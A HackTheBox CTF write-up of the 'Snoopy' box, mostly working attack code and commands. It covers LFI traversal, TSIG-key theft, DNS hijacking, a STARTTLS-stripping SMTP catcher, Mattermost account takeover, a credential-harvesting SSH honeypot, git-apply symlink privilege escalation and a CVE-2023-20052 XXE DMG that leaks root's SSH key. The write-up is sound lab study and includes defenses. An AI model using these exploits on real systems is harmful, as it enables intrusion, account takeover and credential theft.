---
tags:
  - CTF
  - HackTheBox
  - writeup
  - linux
  - hard
  - lfi
  - dns-zone-transfer
  - bind9
  - tsig
  - ddns
  - dns-hijack
  - smtp-capture
  - mattermost
  - password-reset
  - ssh-honeypot
  - git-apply
  - symlink-attack
  - clamav
  - cve-2023-20052
  - xxe
  - dmg
difficulty: Hard
platform: HackTheBox
date: 2026-05-21
status: Pwned ✅
flags:
  user: d13338c3bd6d8c60019ab0596004bfe2
  root: 0674664ad0be2ee843536724e8b5b28a
---

# Snoopy — HackTheBox

## Summary

Snoopy is a Hard Linux box where the foothold requires chaining DNS zone transfer → LFI (`....//` bypass) → BIND TSIG key extraction → DDNS hijack of the mail subdomain → SMTP capture of Mattermost password resets → authenticated access to a private channel with a custom slash command → SSH honeypot interception of `cbrown`'s credentials. Privilege escalation to `sbrown` uses a `git apply` rename-symlink-then-write-through-symlink primitive that bypasses git's symlink protection. Final root is via CVE-2023-20052 (ClamAV DMG XXE) by hand-crafting a UDIF DMG with `&xxe;` substitutions in the property list, leaking root's SSH private key through `clamscan --debug`.

---

## Flags

| Flag | Value |
|------|-------|
| User flag | `d13338c3bd6d8c60019ab0596004bfe2` |
| Root flag | `0674664ad0be2ee843536724e8b5b28a` |

---

## Enumeration

```bash
# /etc/hosts entry
echo "10.129.229.5 snoopy.htb mm.snoopy.htb mattermost.snoopy.htb" | sudo tee -a /etc/hosts

# Initial nmap
nmap -sCV -p- --min-rate 5000 -oN nmap.full 10.129.229.5
# 22/tcp  open  ssh     OpenSSH 8.9p1
# 53/tcp  open  domain  BIND 9.18.12
# 80/tcp  open  http    nginx 1.18.0 ("SnoopySec Bootstrap Template")
```

> [!tip]
> **Always check for DNS zone transfer when port 53 is open.** It's a free directory listing of every subdomain and internal host the target exposes.

```bash
# DNS zone transfer
dig axfr snoopy.htb @10.129.229.5
# mattermost.snoopy.htb → 172.18.0.3 (Docker)
# mm.snoopy.htb          → 127.0.0.1
# postgres.snoopy.htb    → 172.18.0.2
# provisions.snoopy.htb  → 172.18.0.4
# www.snoopy.htb         → 127.0.0.1
# ns1.snoopy.htb         → 10.0.50.10
# ns2.snoopy.htb         → 10.0.51.10
```

Web recon on the main site revealed a `SnoopySec` company page with a team roster (cschultz, sbrown, hangel, lpelt), and a contact page noting `mail.snoopy.htb is currently offline`. A `/download` endpoint accepted a `?file=` parameter that returned ZIP archives of press materials.

```bash
# /download endpoint behavior
curl "http://snoopy.htb/download?file=announcement.pdf" -o announcement.zip  # 27KB
curl "http://snoopy.htb/download?file=" -o press_release.zip                  # 11MB full bundle
```

---

## Step 1 — DNS Zone Transfer + Mattermost Discovery

```bash
# Identify Mattermost version
curl -H "Host: mm.snoopy.htb" http://10.129.229.5/api/v4/system/ping
# {"AndroidLatestVersion":"","AndroidMinVersion":"","DesktopLatestVersion":"","DesktopMinVersion":"","IosLatestVersion":"","IosMinVersion":"","status":"OK"}

curl -sI -H "Host: mm.snoopy.htb" http://10.129.229.5/api/v4/config/client
# X-Version-Id: 7.9.0.7.9.0.c7ce78937711597df2938cf8dd2034c7.false
# Mattermost 7.9.0 (Mar 2023 build)

# Enumerate users via Team page (4 users found):
# cschultz (Charles Schultz - CEO)
# sbrown   (Sally Brown - PM)
# hangel   (Heather Angel - CTO)
# lpelt    (Lucy Van Pelt - Accountant)
# Plus cbrown (Charlie Brown - exists in /etc/passwd but not on Team page)
```

---

## Step 2 — LFI via Path Traversal Bypass (`....//`)

Testing the `/download` endpoint with standard `../` path traversal returned empty responses, suggesting non-recursive filter sanitization. The `....//` bypass works because the sanitizer replaces `../` with empty string once, leaving `../` behind after substitution.

```bash
# Confirm LFI
curl "http://snoopy.htb/download?file=....//....//....//....//....//....//....//....//etc/passwd" -o passwd.zip
unzip -p passwd.zip
# Reveals users including: cbrown, sbrown, clamav
```

> [!warning]
> **Non-recursive filter bypass: `....//`** — When a filter replaces `../` once per occurrence without iterating, `....//` becomes `../` after the substitution. Other variants: `..././`, `....\/`, URL-encoding, double-encoding.

```bash
# Extract BIND configuration
curl "http://snoopy.htb/download?file=....//....//....//....//....//....//....//....//etc/bind/named.conf" -o named.zip
unzip -p named.zip

# Extract the TSIG key
curl "http://snoopy.htb/download?file=....//....//....//....//....//....//....//....//etc/bind/named.conf.local" -o local.zip
unzip -p local.zip

# Key extracted:
# key "rndc-key" {
#     algorithm hmac-sha256;
#     secret "BEqUtce80uhu3TOEGJJaMlSx9WT2pkdeCtzBeDykQQA=";
# };
# zone "snoopy.htb" { allow-update { key "rndc-key"; }; };
```

---

## Step 3 — DDNS Hijack of `mail.snoopy.htb`

The TSIG key authorizes dynamic updates to the `snoopy.htb` zone. Since the contact page declared `mail.snoopy.htb` offline (i.e., the record doesn't currently exist), we can create one pointing at our attacker IP.

```bash
nsupdate -y "hmac-sha256:rndc-key:BEqUtce80uhu3TOEGJJaMlSx9WT2pkdeCtzBeDykQQA=" << 'EOF'
server 10.129.229.5
zone snoopy.htb
update add mail.snoopy.htb 3600 A 10.10.14.87
send
EOF

# Verify
dig mail.snoopy.htb @10.129.229.5 +short
# 10.10.14.87
```

> [!important]
> **HTB DNS cleanup is periodic.** The added record disappears every few minutes due to box-side cleanup. Re-run `nsupdate` immediately before each Mattermost password reset trigger.

---

## Step 4 — SMTP Capture Server

With `mail.snoopy.htb` pointing at us, Mattermost will deliver password reset emails to our box. Build an SMTP catcher that:
1. Accepts plaintext SMTP (rejects STARTTLS to force fallback)
2. Logs the full DATA payload (which contains the reset URL with token)

```python
#!/usr/bin/env python3
# /home/kali/ctf/snoopy/exploit/smtp_catch.py
import socket, threading, sys

def handle(client, addr):
    print(f"[+] Connection from {addr}")
    client.sendall(b"220 mail.snoopy.htb ESMTP\r\n")
    try:
        while True:
            data = client.recv(4096)
            if not data:
                break
            for line in data.decode(errors='ignore').splitlines():
                print(f"  <-- {line}")
            if data.startswith(b"EHLO") or data.startswith(b"HELO"):
                client.sendall(b"250-mail.snoopy.htb\r\n250 OK\r\n")
            elif data.startswith(b"STARTTLS"):
                client.sendall(b"502 STARTTLS not supported\r\n")  # force plaintext
            elif data.startswith(b"MAIL FROM"):
                client.sendall(b"250 OK\r\n")
            elif data.startswith(b"RCPT TO"):
                client.sendall(b"250 OK\r\n")
            elif data.startswith(b"DATA"):
                client.sendall(b"354 End data with <CR><LF>.<CR><LF>\r\n")
            elif data.strip() == b".":
                client.sendall(b"250 OK queued\r\n")
            elif data.startswith(b"QUIT"):
                client.sendall(b"221 Bye\r\n")
                break
    except Exception as e:
        print(f"[!] {e}")
    client.close()

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(('0.0.0.0', 25))
sock.listen(10)
print("[*] SMTP catcher listening on 0.0.0.0:25")
while True:
    c, a = sock.accept()
    threading.Thread(target=handle, args=(c, a), daemon=True).start()
```

```bash
sudo python3 smtp_catch.py
```

> [!tip]
> **STARTTLS rejection forces plaintext fallback.** Many SMTP clients try opportunistic TLS first; returning a 502 makes them fall back to cleartext where credentials and content are recoverable.

---

## Step 5 — Mattermost Password Reset Capture (cschultz)

```bash
# Trigger reset (mail subdomain must be hijacked immediately before)
curl -X POST -H "Host: mm.snoopy.htb" -H "Content-Type: application/json" \
  http://10.129.229.5/api/v4/users/password/reset/send \
  -d '{"email":"cschultz@snoopy.htb"}'
# {"status":"OK"}

# SMTP catcher captures the reset URL:
# http://mm.snoopy.htb/reset_password_complete?token=99mcf8mk8tr8fywginnsr163jc

# Reset password
curl -X POST -H "Host: mm.snoopy.htb" -H "Content-Type: application/json" \
  http://10.129.229.5/api/v4/users/password/reset \
  -d '{"token":"99mcf8mk8tr8fywginnsr163jc","new_password":"SnoopyPwn2026!"}'

# Login
curl -sv -X POST -H "Host: mm.snoopy.htb" -H "Content-Type: application/json" \
  http://10.129.229.5/api/v4/users/login \
  -d '{"login_id":"cschultz@snoopy.htb","password":"SnoopyPwn2026!"}' 2>&1 | grep Token
# Token: <cschultz_session_token>
```

cschultz turns out to have only `system_user` role and access to Town Square + Off-Topic — no private channels.

---

## Step 6 — Channel Recon Reveals Server Provisioning + cbrown Privileges

```bash
TOKEN="<cschultz_token>"
TEAM_ID="ftqg1pg37b848mb4ahr9ubs44o"

# Read Town Square — references a "new channel for server provisioning"
curl -s -H "Host: mm.snoopy.htb" -H "Authorization: Bearer ${TOKEN}" \
  "http://10.129.229.5/api/v4/channels/<town_sq_id>/posts?per_page=50"

# Enumerate all team channels (visible even if not a member)
curl -s -H "Host: mm.snoopy.htb" -H "Authorization: Bearer ${TOKEN}" \
  "http://10.129.229.5/api/v4/teams/${TEAM_ID}/channels?per_page=100"
# Server Provisioning channel id: 1y44iksg8prfmmquxrgfkuq5ac (name: it-support, private)

# Enumerate custom slash commands
curl -s -H "Host: mm.snoopy.htb" -H "Authorization: Bearer ${TOKEN}" \
  "http://10.129.229.5/api/v4/commands?team_id=${TEAM_ID}&per_page=100"
# Found: trigger "server_provision" (id 5x9nrekg4pd13gg4uq67ow1dqa)
# Description: "Request an IT staff member to provision a new server"

# Resolve user IDs to find who has elevated roles
curl -s -H "Authorization: Bearer ${TOKEN}" "http://10.129.229.5/api/v4/users/${cbrown_id}"
# cbrown roles: system_user system_user_access_token system_post_all
```

> [!note]
> **Channel membership ≠ channel visibility.** Mattermost lets team members enumerate all team channels even without join access. The 403 on `/posts` only fires on read — `/channels` lists everything.

---

## Step 7 — Reset cbrown's Password

Same DDNS+SMTP pattern, refresh DNS first since HTB cleaned it:

```bash
# Re-add DNS
nsupdate -y "hmac-sha256:rndc-key:BEqUtce80uhu3TOEGJJaMlSx9WT2pkdeCtzBeDykQQA=" << 'EOF'
server 10.129.229.5
zone snoopy.htb
update add mail.snoopy.htb 3600 A 10.10.14.87
send
EOF

# Trigger reset
curl -X POST -H "Host: mm.snoopy.htb" -H "Content-Type: application/json" \
  http://10.129.229.5/api/v4/users/password/reset/send \
  -d '{"email":"cbrown@snoopy.htb"}'
# {"status":"OK"}

# Capture token from SMTP catcher: ptiim9gumhzchkd1pze7ouxjyyh8rfwjxg9jeb1nz8qqehzsicec9j6aec9hb4oi

# Reset to known password
curl -X POST -H "Host: mm.snoopy.htb" -H "Content-Type: application/json" \
  http://10.129.229.5/api/v4/users/password/reset \
  -d '{"token":"ptiim9gumhzchkd1pze7ouxjyyh8rfwjxg9jeb1nz8qqehzsicec9j6aec9hb4oi","new_password":"CharlieBrownPwn2026!"}'

# Login as cbrown — now has access to Server Provisioning channel
```

---

## Step 8 — SSH Honeypot for cbrown Credentials

The custom `/server_provision` slash command opens an interactive Mattermost dialog with four fields: Email, Department (Engineering/Sales/HR), Operating System (Linux TCP/2222 or Windows TCP/5985-Disabled), and Server IP.

> [!important]
> **The OS dropdown reveals the port — 2222 for Linux.** When the form is submitted, the backend automation SSHes to the provided IP on the listed port using cbrown's stored credentials. Set the honeypot on the matching port.

Build a Paramiko-based SSH honeypot that logs auth attempts and falls back to password after rejecting pubkey:

```python
#!/usr/bin/env python3
# ssh_honeypot.py
import socket, threading, paramiko, sys

HOST_KEY = paramiko.RSAKey.generate(2048)

class HoneypotServer(paramiko.ServerInterface):
    def __init__(self, addr):
        self.addr = addr
    def check_auth_password(self, username, password):
        print(f"\n[!] CAPTURED from {self.addr}")
        print(f"    Username: {username}")
        print(f"    Password: {password}\n", flush=True)
        with open('/tmp/captured_creds.txt', 'a') as f:
            f.write(f"{self.addr}\t{username}\t{password}\n")
        return paramiko.AUTH_SUCCESSFUL
    def check_auth_publickey(self, username, key):
        return paramiko.AUTH_FAILED  # force password fallback
    def get_allowed_auths(self, username):
        return 'password,publickey'
    def check_channel_request(self, kind, chanid):
        return paramiko.OPEN_SUCCEEDED

def handle(client, addr):
    try:
        t = paramiko.Transport(client)
        t.add_server_key(HOST_KEY)
        t.start_server(server=HoneypotServer(f"{addr[0]}:{addr[1]}"))
        chan = t.accept(20)
        if chan:
            chan.close()
        t.close()
    except Exception as e:
        print(f"[!] error: {e}")

port = int(sys.argv[1]) if len(sys.argv) > 1 else 22
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
sock.bind(('0.0.0.0', port))
sock.listen(100)
print(f"[*] SSH honeypot listening on 0.0.0.0:{port}")
while True:
    c, a = sock.accept()
    print(f"[+] Connection from {a[0]}:{a[1]}")
    threading.Thread(target=handle, args=(c, a), daemon=True).start()
```

```bash
# Start honeypot on port 2222 (matching Linux dropdown)
sudo python3 ssh_honeypot.py 2222

# In Mattermost web UI as cbrown, submit /server_provision form with:
#   Email: anything@snoopy.htb
#   Department: Engineering
#   Operating System: Linux - TCP/2222
#   Server IP: 10.10.14.87
```

Honeypot immediately captures:
```
[!] CAPTURED from 10.129.229.5:52346
    Username: cbrown
    Password: sn00pedcr3dential!!!
```

---

## Step 9 — SSH as cbrown + sudo Reconnaissance

```bash
ssh cbrown@10.129.229.5
# password: sn00pedcr3dential!!!

cbrown@snoopy:~$ sudo -l
# (sbrown) PASSWD: /usr/bin/git ^apply -v [a-zA-Z0-9.]+$
```

The regex `^apply -v [a-zA-Z0-9.]+$` constrains the filename argument to alphanumeric + dots only (no slashes, no flags). This is the privilege escalation primitive.

> [!note]
> **`.bash_history` and `.viminfo` symlinked to `/dev/null`** — the box explicitly suppresses shell history. Standard CTF anti-forensics.

---

## Step 10 — Privilege Escalation: git apply Rename-Symlink Attack

Git 2.34 refuses to write through existing symlinks (post CVE-2017-1000117 hardening). The bypass: include a **rename operation** that creates a new symlink owned by the target user, then **create a new file** at a path that traverses through the renamed symlink.

```bash
cd /tmp
rm -rf snoopy_pwn && mkdir snoopy_pwn && cd snoopy_pwn
git init -q

# Generate our SSH keypair
ssh-keygen -t rsa -b 2048 -f /tmp/sbrown_key -N ''

# Create a symlink as cbrown pointing to sbrown's .ssh directory
ln -s /home/sbrown/.ssh symlink

# Craft the two-stage patch in ONE file
PUBKEY=$(cat /tmp/sbrown_key.pub)
cat > exploit.patch << EOF
diff --git a/symlink b/renamed-symlink
similarity index 100%
rename from symlink
rename to renamed-symlink
--
diff --git /dev/null b/renamed-symlink/authorized_keys
new file mode 100644
index 0000000..039727e
--- /dev/null
+++ b/renamed-symlink/authorized_keys
@@ -0,0 +1,1 @@
+$PUBKEY
EOF

# Make readable by sbrown
chmod 755 /home/cbrown 2>/dev/null
chmod 777 /tmp/snoopy_pwn

# Apply with sudo
sudo -u sbrown /usr/bin/git apply -v exploit.patch
# Checking patch symlink => renamed-symlink...
# Checking patch renamed-symlink/authorized_keys...
# warning: unable to unlink 'symlink': Operation not permitted
# Applied patch symlink => renamed-symlink cleanly.
# Applied patch renamed-symlink/authorized_keys cleanly.
```

The "unable to unlink" warning is expected — git running as sbrown can't delete cbrown's original symlink, but the rename target (`renamed-symlink`) gets created fresh and owned by sbrown. The second hunk creates `renamed-symlink/authorized_keys`, which resolves through the new symlink to `/home/sbrown/.ssh/authorized_keys`.

```bash
chmod 600 /tmp/sbrown_key
ssh -i /tmp/sbrown_key sbrown@127.0.0.1
# Welcome to Ubuntu 22.04.2 LTS

sbrown@snoopy:~$ cat user.txt
# d13338c3bd6d8c60019ab0596004bfe2
```

> [!important]
> **Why the rename bypasses the symlink check:** Git's symlink protection checks if the *existing on-disk file* at the patch target path is a symlink before writing. The rename operation creates a fresh symlink at a *new* path — git's check sees no pre-existing file at `renamed-symlink/authorized_keys` (it's a path being created), and the symlink traversal happens at the filesystem layer during the file create, not in git's protection logic.

---

## Step 11 — Root via CVE-2023-20052 (ClamAV DMG XXE)

```bash
sbrown@snoopy:~$ sudo -l
# (root) NOPASSWD: /usr/local/bin/clamscan ^--debug /home/sbrown/scanfiles/[a-zA-Z0-9.]+$

sbrown@snoopy:~$ clamscan --version
# ClamAV 1.0.0/26853/...  ← vulnerable to CVE-2023-20052
```

CVE-2023-20052 is an XXE in ClamAV's DMG file parser. The DMG property list is parsed with XML entity substitution enabled, and `clamscan --debug` echoes the parsed `blkx` value to stderr. We craft a DMG where `<key>blkx</key>` becomes `<key>&xxe;</key>` and the entity points at `/root/.ssh/id_rsa`.

**Problem:** the standard exploit (`nokn0wthing/CVE-2023-20052`) requires building `libdmg-hfsplus` for the `dmg` binary. On modern Kali, this fails because:
- `filevault.c` uses OpenSSL 3.0-deprecated functions (`HMAC_Init_ex`, `AES_set_decrypt_key`)
- The provided Docker base (Debian Stretch) has expired GPG keys

**Solution:** Hand-craft a minimal DMG with a Python script. ClamAV's DMG parser only needs:
1. A "koly" UDIF trailer at the end of the file
2. The trailer pointing at an XML plist somewhere in the file
3. The plist containing `blkx` references and an `&xxe;` entity expansion

```python
#!/usr/bin/env python3
# make_dmg.py
import struct

PAYLOAD = b'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist [<!ENTITY xxe SYSTEM "file:///root/.ssh/id_rsa">]>
<plist version="1.0">
<dict>
    <key>resource-fork</key>
    <dict>
        <key>&xxe;</key>
        <array>
            <dict>
                <key>Attributes</key>
                <string>0x0050</string>
                <key>CFName</key>
                <string>&xxe;</string>
                <key>Data</key>
                <data>&xxe;</data>
                <key>ID</key>
                <string>0</string>
                <key>Name</key>
                <string>&xxe;</string>
            </dict>
        </array>
    </dict>
</dict>
</plist>'''

data_fork = b'\x00' * 512
plist_offset = len(data_fork)
plist_length = len(PAYLOAD)

# UDIF trailer (512 bytes, big-endian)
trailer  = b'koly'                                # signature
trailer += struct.pack('>I', 4)                   # version
trailer += struct.pack('>I', 512)                 # header_size
trailer += struct.pack('>I', 0x10000)             # flags
trailer += struct.pack('>Q', 0)                   # running_data_fork_offset
trailer += struct.pack('>Q', 0)                   # data_fork_offset
trailer += struct.pack('>Q', len(data_fork))      # data_fork_length
trailer += struct.pack('>Q', 0)                   # rsrc_fork_offset
trailer += struct.pack('>Q', 0)                   # rsrc_fork_length
trailer += struct.pack('>I', 0)                   # segment_number
trailer += struct.pack('>I', 1)                   # segment_count
trailer += b'\x00' * 16                           # segment_id
trailer += struct.pack('>I', 0)                   # data_fork_checksum_type
trailer += struct.pack('>I', 0)                   # data_fork_checksum_size
trailer += b'\x00' * 128                          # data_fork_checksum
trailer += struct.pack('>Q', plist_offset)        # XML offset  ← critical
trailer += struct.pack('>Q', plist_length)        # XML length  ← critical
trailer += b'\x00' * 120                          # reserved1
trailer += struct.pack('>I', 0)                   # checksum_type
trailer += struct.pack('>I', 0)                   # checksum_size
trailer += b'\x00' * 128                          # checksum
trailer += struct.pack('>I', 1)                   # image_variant
trailer += struct.pack('>Q', 1)                   # sector_count
trailer += b'\x00' * 12                           # reserved2/3/4

with open('/tmp/exploit.dmg', 'wb') as f:
    f.write(data_fork)
    f.write(PAYLOAD)
    f.write(trailer)
```

```bash
# Build on Kali
python3 make_dmg.py
ls -la /tmp/exploit.dmg
# 1678 bytes

# Serve to Snoopy
cd /tmp && python3 -m http.server 8888 &
```

```bash
# On Snoopy as sbrown
cd ~/scanfiles
wget http://10.10.14.87:8888/exploit.dmg

# Trigger the exploit
sudo /usr/local/bin/clamscan --debug /home/sbrown/scanfiles/exploit.dmg 2>&1 \
  | grep -A40 'wanted blkx'
```

Output:
```
LibClamAV debug: cli_scandmg: Found koly block @ 1233
LibClamAV debug: cli_scandmg: data offset 0 len 512
LibClamAV debug: cli_scandmg: XML offset 512 len 654
LibClamAV debug: cli_scandmg: Matched blkx
LibClamAV debug: cli_scandmg: wanted blkx, text value is -----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABlwAAAAdzc2gtcn
...
-----END OPENSSH PRIVATE KEY-----
```

> [!tip]
> **Why `&xxe;` must replace `blkx` (not just go in `<data>`):** ClamAV's debug log emits `wanted blkx, text value is <expanded entity>` only when the literal key it's searching for (`blkx`) was found AND substituted. If you only put `&xxe;` in `<data>`, the libxml2 parser substitutes it but clamscan tries to base64-decode the result and fails silently. Putting `&xxe;` in the `<key>` element matches the search and prints the substituted content to debug.

```bash
# Save the leaked key and login as root
cat > /tmp/root_key << 'EOF'
-----BEGIN OPENSSH PRIVATE KEY-----
<full key>
-----END OPENSSH PRIVATE KEY-----
EOF
chmod 600 /tmp/root_key

ssh -i /tmp/root_key root@127.0.0.1
# uid=0(root) gid=0(root) groups=0(root)

root@snoopy:~# cat /root/root.txt
# 0674664ad0be2ee843536724e8b5b28a
```

---

## Attack Chain Summary

```
Port 53 zone transfer → discovers mm.snoopy.htb, mattermost subdomain, mail offline
  ↓
Port 80 /download endpoint → LFI via ....// bypass
  ↓
/etc/bind/named.conf + named.conf.local → BIND TSIG rndc-key + allow-update on snoopy.htb zone
  ↓
nsupdate with TSIG → hijack mail.snoopy.htb → 10.10.14.87
  ↓
SMTP catcher on :25 (rejects STARTTLS) → captures Mattermost reset URLs
  ↓
Reset cschultz password → enumerate team channels → find Server Provisioning + /server_provision
  ↓
Reset cbrown password (cbrown has system_post_all + channel access)
  ↓
Submit /server_provision form with Linux/TCP-2222 + IP 10.10.14.87
  ↓
SSH honeypot on :2222 → captures cbrown:sn00pedcr3dential!!!
  ↓
SSH as cbrown → sudo -l reveals git apply as sbrown
  ↓
git apply rename-symlink patch → write to /home/sbrown/.ssh/authorized_keys
  ↓
SSH as sbrown → user.txt
  ↓
sudo -l: clamscan --debug as root
  ↓
Hand-craft minimal DMG with &xxe; entity → /root/.ssh/id_rsa
  ↓
sudo clamscan --debug exploit.dmg → leaks root SSH key via XXE
  ↓
SSH as root → root.txt
```

---

## Key Concepts

**Non-recursive filter bypass with `....//`**  
Path-traversal filters that replace `../` with empty string in a single pass are defeated by `....//`. After the substitution removes one `../`, the remaining `../` is the active traversal sequence. The same pattern works against filters that replace `..` or `/` non-recursively. Defense: recursive substitution loop, OR canonicalization (`realpath()` + prefix check) instead of pattern blacklisting.

**TSIG-authenticated DDNS as an attack primitive**  
BIND's TSIG (Transaction Signature) mechanism allows authenticated dynamic DNS updates via shared secret keys. When the key is leaked (LFI, config exposure, accidental commit), an attacker can rewrite zone records they shouldn't control. The `allow-update` directive in `named.conf.local` is the smoking gun — any zone with `allow-update { key "..."; }` and a discoverable key is hijackable. Defense: store TSIG keys in mode-0600 files outside web-accessible paths, rotate keys after any LFI incident, restrict `allow-update` to specific record types where possible.

**Mattermost interactive dialogs reveal slash-command attack surface**  
Mattermost slash commands can open interactive dialogs (modal forms) that submit to backend webhook URLs. The dialog config (field names, URL, allowed values) is sent to the client at form-open time, not on submission. To enumerate attack surface, drive the UI in a browser with Network tab open, then capture the `submit` POST. Dropdown enums reveal infrastructure (ports, internal services) the backend will interact with. Defense: never trust client-side form values; validate IPs against allowlists; segregate provisioning networks from production credentials.

**Git apply symlink protection vs rename-and-write-through**  
After CVE-2017-1000117, `git apply` refuses to write through a symlink if one exists at the target path. The protection checks the on-disk state of the target before write. The bypass: include a rename operation in the patch that creates a NEW symlink owned by the target user, then create a new file at a path that traverses through the just-created symlink. Git's check sees no pre-existing file at the new path, so it allows the write — and the kernel resolves the symlink to the protected location during the file create syscall. Defense: never grant sudo on `git apply` with user-controlled patches; if you must, use `git apply --no-symlinks` and require patches from a trusted location only.

**CVE-2023-20052: XXE in ClamAV's DMG parser**  
ClamAV 1.0.0 and earlier enable XML entity substitution when parsing DMG property lists. The parser looks for a `blkx` key in the plist and logs the resolved value when `--debug` is enabled. By replacing `<key>blkx</key>` with `<key>&xxe;</key>` and defining the entity to point at a local file, the file content is substituted into the parsed XML AND echoed to debug output. The CVSS score is 5.3 (medium) because the leak requires `--debug`, but in a sudo context where `--debug` is allowed and stderr is observable, it becomes a full arbitrary-file-read primitive against any file readable by the clamscan user (root in our case). Patched in ClamAV 0.103.8, 0.105.2, and 1.0.1 by disabling entity substitution in the DMG parser.

**Hand-crafting binary file formats vs vendored tooling**  
When the canonical exploit chain requires a build dependency that's broken on modern systems (libdmg-hfsplus + OpenSSL 3 deprecations + Debian Stretch GPG expiry), it's often faster to hand-craft the minimum viable file directly. UDIF DMG only requires a 512-byte `koly` trailer pointing at an XML plist; the data fork can be all zeros. Reading the format spec and writing a 30-line Python builder beat 30+ minutes of build troubleshooting.

---

## Detection / Defense

| Control | What It Prevents |
|---------|------------------|
| Restrict zone transfers (`allow-transfer { key only; }`) | Initial subdomain enumeration |
| Recursive sanitization of `../` OR canonicalize paths server-side | LFI via `....//` and variants |
| Store TSIG keys outside web-document roots, mode 0600 | TSIG key exfiltration via LFI |
| Restrict `allow-update` to specific record types and source IPs | Arbitrary zone hijack |
| Mandatory TLS on internal SMTP (no plaintext fallback) | Password reset capture via DNS hijack |
| Mattermost: enforce MFA, restrict password reset email validation | Account takeover via reset capture |
| Audit custom slash commands and interactive dialogs for IP allowlists | Honeypot-based credential capture |
| Network segmentation between Mattermost automation host and target SSH hosts | SSH credential exposure in automation |
| Never grant sudo on `git apply` with attacker-controllable patches | git rename-symlink privilege escalation |
| Patch ClamAV to 0.103.8+, 0.105.2+, or 1.0.1+ | CVE-2023-20052 XXE |
| Restrict `clamscan --debug` in production; never sudo with debug enabled | Information leak via XXE debug echo |

---

## Dead Ends

| Approach | Why It Failed |
|----------|---------------|
| `../` standard LFI traversal | Filter sanitizes `../` to empty, single-pass |
| `git apply` with new-symlink-then-write-through-same-path | Git 2.34 detects pre-existing symlink, refuses write |
| `git apply` with delete-old-create-new-regular-file pattern | Deletes the symlink, creates regular file at `/tmp/evil` — doesn't reach sbrown's `.ssh/` |
| libdmg-hfsplus build on modern Kali | OpenSSL 3 deprecations in `filevault.c` (HMAC_Init_ex, AES_set_decrypt_key) |
| nokn0wthing Docker build | Debian Stretch security repo has expired GPG keys (EXPKEYSIG AA8E81B4331F7F50) |
| Hand-crafted DMG with `&xxe;` only in `<data>` element | libxml2 substitutes, but clamscan tries base64-decode of raw key bytes and fails silently — no debug echo |

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `dig` | DNS queries + zone transfer (AXFR) |
| `curl` | HTTP / API enumeration, exploit delivery |
| `nsupdate` | TSIG-authenticated DNS dynamic updates |
| `python3` (stdlib) | SMTP catcher, SSH honeypot, DMG hand-crafting |
| `paramiko` | SSH honeypot server backend |
| Firefox + Dev Tools | Mattermost dialog interaction + Network capture |
| `ssh-keygen` | Generate keypair for sbrown / root access |
| `ssh` | Pivot through cbrown → sbrown → root |
| `git` (as sbrown via sudo) | Privilege escalation primitive |
| `clamscan` (as root via sudo) | XXE-based file disclosure |

---

## Lessons Learned

1. **Enumerate every subdomain, then every channel, then every command.** The Server Provisioning channel was invisible to cschultz at `/users/me/channels` but visible at `/teams/<id>/channels`. The custom `/server_provision` command was invisible until you queried `/api/v4/commands` by team_id. Default API list calls hide things; named-resource enumeration reveals them.

2. **When DDNS works, the cleanup interval matters.** HTB resets the snoopy.htb zone every few minutes. Re-run `nsupdate` immediately before each Mattermost trigger — otherwise the reset email goes to a nonexistent server and you wait another 24h for the link to expire before retry slots open.

3. **STARTTLS rejection is a credential capture primitive.** Mattermost and most Go-based services try opportunistic TLS first. A 502 response to STARTTLS forces plaintext fallback. Useful any time you can MITM the SMTP path — DNS hijack, ARP spoof, route injection.

4. **Read the dropdown options in any interactive form.** The Operating System dropdown had `Linux - TCP/2222` baked in. Without that, the honeypot would have been on the wrong port and we'd have seen connection attempts hitting closed ports while wondering why credentials never appeared.

5. **Git's symlink protection has a directional bias.** It checks "is the target a symlink?" but not "did this patch CREATE a symlink in the same operation that I'm now writing through?" The rename-then-write-into pattern exploits the time-between-checks-in-one-patch. Useful general lesson: when a security control checks state at one point in a multi-step operation, look for chains where state changes between checks.

6. **When upstream tooling won't build, build the minimum viable format yourself.** I burned 30+ minutes on libdmg-hfsplus before pivoting to hand-crafting a DMG with `struct.pack`. The format spec was readable, the trailer was 512 bytes, and a 30-line Python script worked. Vendored exploit tools are nice but their dependency graphs rot; format specs don't.

7. **XXE debug-leak patterns require putting the entity in the LOGGED field, not just any field.** The clamscan debug echo prints the value of `blkx` keys specifically. Putting `&xxe;` only in `<data>` triggers the libxml2 substitution but produces no observable output. Always trace WHICH field gets logged or echoed before structuring the payload.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Service enumeration |
| `dig` | DNS reconnaissance + AXFR |
| `nsupdate` | TSIG-authenticated DDNS update |
| `curl` | HTTP API exploitation, file fetch |
| `unzip` | LFI archive extraction |
| `python3` | SMTP catcher, SSH honeypot, DMG builder |
| `paramiko` | SSH honeypot library |
| Firefox + Dev Tools | Mattermost dialog inspection |
| `ssh-keygen` / `ssh` | Pivot keys + login |
| `git apply` | Sudo privilege escalation |
| `clamscan` | Sudo root via XXE |

---

*HackTheBox — Snoopy | Pwned*
